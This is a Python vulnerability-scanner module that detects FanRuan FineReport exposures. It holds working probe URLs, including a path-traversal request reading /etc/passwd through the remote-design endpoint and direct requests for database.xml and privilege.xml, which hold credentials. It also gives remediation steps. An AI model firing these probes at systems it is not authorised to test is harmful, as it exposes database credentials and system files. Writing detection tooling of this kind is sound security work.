"""帆软 FineReport 检测 POC

帆软 FineReport 是国内市场占有率最高的 BI 报表工具，广泛部署于政府/国企/金融行业。
覆盖：
  - 任意文件读取 (CVE-2023-22868 / privilege.xml 路径穿越)
  - 未授权访问报表设计器
  - 敏感配置文件泄露 (database.xml, privilege.xml)
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class FineReportPOC(BasePOC):
    tags = ["fanruan", "finereport", "bi", "java", "info_leak", "cms"]
    name = "帆软 FineReport 任意文件读取"
    severity = SEVERITY_CRITICAL
    category = "信息泄露"

    FINGERPRINT_PATHS = [
        "/", "/WebReport/", "/WebReport/ReportServer",
        "/WebReport/ReportServer?op=fs", "/ReportServer",
        "/decision/", "/decision/login",
    ]

    VULN_PATHS = [
        # CVE-2023-22868 任意文件读取
        ("/WebReport/ReportServer?op=fr_remote_design&cmd=design_visit_dev&file=../../../etc/passwd",
         ["root:", "daemon:"], "CVE-2023-22868 任意文件读取 /etc/passwd"),
        # 敏感配置文件
        ("/WebReport/WEB-INF/resources/privilege.xml",
         ["privilege", "root", "manager"], "privilege.xml 权限配置泄露"),
        ("/WebReport/WEB-INF/resources/database.xml",
         ["database", "password", "jdbc", "driver"], "database.xml 数据库配置泄露"),
        ("/WebReport/WEB-INF/web.xml",
         ["<servlet", "web-app"], "WEB-INF/web.xml 暴露"),
        # 报表设计器未授权（高权限操作）
        ("/WebReport/ReportServer?op=fr_remote_design&cmd=design_visit_dev",
         ["remote_design", "design_visit"], "远程报表设计器入口"),
        # 决策平台
        ("/decision/view/ReportServer", ["reportserver", "decision"], "决策平台报表服务"),
        # 插件/版本信息
        ("/WebReport/ReportServer?op=version", ["version", "build", "FineReport"], "版本信息泄露"),
    ]

    FR_INDICATORS = [
        "FineReport", "finereport", "帆软",
        "WebReport", "ReportServer",
        "/WebReport/ReportServer",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_fr = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue

            combined = text + str(headers)
            if any(ind.lower() in combined.lower() for ind in self.FR_INDICATORS):
                is_fr = True
                break

            # Set-Cookie 特征
            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["FR_", "FINEREPORT", "FS_"]):
                    is_fr = True
                    break

            if is_fr:
                break

        if not is_fr:
            return None

        self.logger.log("  [FineReport] 检测到帆软 FineReport，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            has_file_read = any("任意文件读取" in f["desc"] for f in findings)
            has_db_config = any("database" in f["desc"] for f in findings)

            detail_lines = [f"帆软 FineReport 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            if has_file_read:
                detail_lines.append(
                    "\n任意文件读取可导致：\n"
                    "  - 读取 database.xml 获取数据库连接密码\n"
                    "  - 读取 privilege.xml 获取用户权限信息\n"
                    "  - 读取 /etc/passwd 或 Windows 系统文件\n"
                    "  - 结合 FineReport 10.0/11.0 历史漏洞实现 RCE"
                )
            if has_db_config:
                detail_lines.append(
                    "\n数据库配置文件可直接访问！攻击者可直接获取数据库连接信息。"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 升级 FineReport 到最新版本（2023.06.30+ 安全补丁）\n"
                    "2. 限制 /WebReport/ReportServer 接口的外部访问\n"
                    "3. 关闭 fr_remote_design 远程设计功能（如非必要）\n"
                    "4. 配置 Nginx/WAF 拦截路径中包含 ../ 的请求\n"
                    "5. 禁止直接访问 WEB-INF 目录"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为帆软 FineReport，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="FineReport 指纹已确认",
            solution="确认版本后查找对应 CVE，升级到最新安全补丁版本",
        ))
        return True
